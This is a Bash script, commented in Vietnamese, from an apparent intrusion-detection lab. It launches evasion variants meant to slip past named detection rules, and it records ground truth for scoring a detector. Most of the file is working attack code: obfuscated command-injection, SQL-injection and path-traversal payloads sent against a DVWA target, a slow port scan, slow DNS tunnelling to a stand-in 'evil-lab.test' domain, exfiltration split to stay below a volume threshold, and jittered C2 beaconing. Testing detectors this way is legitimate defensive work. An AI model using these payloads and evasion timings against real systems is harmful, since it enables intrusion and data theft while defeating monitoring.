#!/usr/bin/env bash
# Attack script: bien the ne tranh (S8). Ghi ground_truth voi uc=evasion_<uc goc>.
#   slow-scan      VM1  30 cong, moi cong cach 30 s          (ne Basic - Port Scan: >= 15 cong / 5 phut)
#   web-variants   VM1  payload CMDi/SQLi/LFI viet bien doi  (ne Signature - Web Exploit Payload)
#   slow-dns       VM6  12 truy van tunnel, cach 120 s       (ne UC2: >= 10 subdomain / 15 phut)
#   split-exfil    VM6  3 phan x 8 MB, cach 16 phut          (ne UC3: >= 10 MB / 15 phut)
#   jitter-beacon  VM6  20 beacon, chu ky 10 s lech +-60%    (ne UC4: >= 80% khoang cach deu)
#
# Usage:
#   bash attacks/evasion/run_evasion.sh --type TYPE [--count N] [--gap SEC] [--gt-file PATH]
set -euo pipefail

REPO_ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/../.." && pwd)"
# shellcheck source=../../lab/common.sh
source "$REPO_ROOT/lab/common.sh"
load_env

TYPE=""
COUNT=""
GAP=""
GT_FILE="${GROUND_TRUTH_LOG:-/tmp/idps_ground_truth.jsonl}"

while [[ $# -gt 0 ]]; do
  case "$1" in
    --type) TYPE="${2:-}"; shift 2 ;;
    --count) COUNT="${2:-}"; shift 2 ;;
    --gap) GAP="${2:-}"; shift 2 ;;
    --gt-file) GT_FILE="${2:-$GT_FILE}"; shift 2 ;;
    -h|--help) sed -n '2,11p' "$0"; exit 0 ;;
    *) die "Unknown argument: $1" ;;
  esac
done

case "$TYPE" in
  slow-scan)     UC=evasion_basic; SRC="$VM1_IP"; DEST="$VM3_IP"; : "${COUNT:=30}" "${GAP:=30}"; ACTION="slow_port_scan" ;;
  web-variants)  UC=evasion_basic; SRC="$VM1_IP"; DEST="$VM3_IP"; : "${COUNT:=1}" "${GAP:=2}"; ACTION="web_payload_variants" ;;
  slow-dns)      UC=evasion_uc2; SRC="$VM6_IP"; DEST="$VM4_RESOLVER_IP"; : "${COUNT:=12}" "${GAP:=120}"; ACTION="slow_dns_tunnel" ;;
  split-exfil)   UC=evasion_uc3; SRC="$VM6_IP"; DEST="$VM1_EXFIL_IP"; : "${COUNT:=3}" "${GAP:=960}"; ACTION="split_exfil_8mb" ;;
  jitter-beacon) UC=evasion_uc4; SRC="$VM6_IP"; DEST="$VM1_C2_IP"; : "${COUNT:=20}" "${GAP:=10}"; ACTION="jitter_beacon_60pct" ;;
  *) die "Can --type slow-scan|web-variants|slow-dns|split-exfil|jitter-beacon" ;;
esac

EPISODE_ID="ep-evasion-${TYPE}-$(date -u +%Y%m%dT%H%M%SZ)-$$"
START_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
CHILD_GT="$(mktemp)"   # script con ghi nhan uc goc vao day; chi giu 1 dong evasion_*
trap 'rm -f "$CHILD_GT"' EXIT
log "[Evasion $TYPE] episode=$EPISODE_ID src=$SRC dest=$DEST count=$COUNT gap=${GAP}s"

pause() { [[ "$1" -lt "$COUNT" ]] && sleep "$GAP"; return 0; }

case "$TYPE" in
  slow-scan)
    for ((i = 1; i <= COUNT; i++)); do
      timeout 1 bash -c "exec 3<>/dev/tcp/${DEST}/$((8999 + i))" 2>/dev/null || true
      pause "$i"
    done ;;
  web-variants)
    base="http://${DEST}/dvwa/vulnerabilities"
    for ((i = 1; i <= COUNT; i++)); do
      # xuong dong thay cho ; | &&   - chen dau \ vao giua ten lenh
      curl -s -m 5 -X POST "$base/exec/" -d 'ip=127.0.0.1%0Awhoami&Submit=Submit' >/dev/null || true
      curl -s -m 5 -X POST "$base/exec/" -d 'ip=127.0.0.1;w\hoami&Submit=Submit' >/dev/null || true
      # comment thay khoang trang   - ....// thay cho ../
      curl -s -m 5 "$base/sqli/?id=1%27+UNION/**/SELECT+user,password+FROM+users--+&Submit=Submit" >/dev/null || true
      curl -s -m 5 --path-as-is "$base/fi/?page=....//....//....//etc/hosts" >/dev/null || true
      pause "$i"
    done ;;
  slow-dns)
    for ((i = 1; i <= COUNT; i++)); do
      lbl="$(python3 -c 'import os, base64; print(base64.b32encode(os.urandom(32)).decode().rstrip("=").lower()[:52])')"
      dig +time=2 +tries=1 @"$DEST" "${lbl}.tun.evil-lab.test" TXT >/dev/null 2>&1 || true
      pause "$i"
    done ;;
  split-exfil)
    for ((i = 1; i <= COUNT; i++)); do
      python3 "$REPO_ROOT/attacks/uc3/run_exfil.py" --dest-ip "$DEST" --port 80 --size-mb 8 --src-host "$SRC" --gt-file "$CHILD_GT"
      pause "$i"
    done ;;
  jitter-beacon)
    python3 "$REPO_ROOT/attacks/uc4/run_beacon.py" --dest-ip "$DEST" --port 80 --count "$COUNT" --interval "$GAP" --jitter 0.6 --src-host "$SRC" --gt-file "$CHILD_GT" ;;
esac

END_TIME="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
printf '{"episode_id":"%s","uc":"%s","start_time":"%s","end_time":"%s","src_host":"%s","dest_host":"%s","action":"%s"}\n' \
  "$EPISODE_ID" "$UC" "$START_TIME" "$END_TIME" "$SRC" "$DEST" "$ACTION" >> "$GT_FILE"
log "[Evasion $TYPE] done; ground_truth appended to $GT_FILE"
